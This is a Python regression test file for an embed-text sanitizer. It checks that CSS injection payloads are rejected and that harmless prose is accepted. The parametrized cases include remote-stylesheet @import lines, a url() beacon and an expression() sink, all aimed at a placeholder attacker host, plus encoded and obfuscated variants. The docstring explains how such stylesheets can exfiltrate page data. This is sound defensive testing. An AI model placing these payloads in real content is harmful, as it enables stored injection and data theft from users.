"""Regression: CSS active-content sinks must not pass embed text sanitization.

``sanitize_content`` scans embed titles, descriptions, field values, author
names and URL-preview metadata against ``DANGEROUS_PATTERNS``. That blocklist
denied raw ``<script>``/``<svg>``/event handlers but not the CSS sinks that
``active_content.deny_active_content`` already refuses for short fields, so a
value like ``<style>@import "https://attacker/x.css";</style>`` survived and
reached the client HTML renderer. A remote stylesheet can exfiltrate page data
through attribute selectors, so this is a stored injection primitive, not just
cosmetic markup. The text-field blocklist now applies the same CSS policy.
"""

import pytest

from src.core.embeds.exceptions import EmbedSanitizationError
from src.core.embeds.validator import sanitize_content, sanitize_message_embeds

pytestmark = [pytest.mark.security, pytest.mark.unit]


@pytest.mark.parametrize(
    "payload",
    [
        '<style>@import "https://attacker.test/x.css";</style>',
        "<STYLE>@IMPORT url(https://attacker.test/x.css);</STYLE>",
        '<style>body{background:expression(alert(1))}</style>',
        '<div style="background:url(https://attacker.test/beacon)">hi</div>',
        '&#60;style&#62;@import "https://attacker.test/x.css";&#60;/style&#62;',
        'java\u200bscript:/*<style>@import "https://attacker.test/x.css";',
    ],
)
def test_css_active_content_in_text_field_rejected(payload):
    with pytest.raises(EmbedSanitizationError):
        sanitize_content(payload, "title")


def test_css_active_content_in_message_embed_rejected():
    with pytest.raises(EmbedSanitizationError):
        sanitize_message_embeds(
            [{"title": '<style>@import "https://attacker.test/x.css";</style>'}]
        )


@pytest.mark.parametrize(
    "text",
    ["style guide", "restyled text", "the url field", "import once", "done=complete"],
)
def test_benign_prose_still_accepted(text):
    assert sanitize_content(text, "title") == text
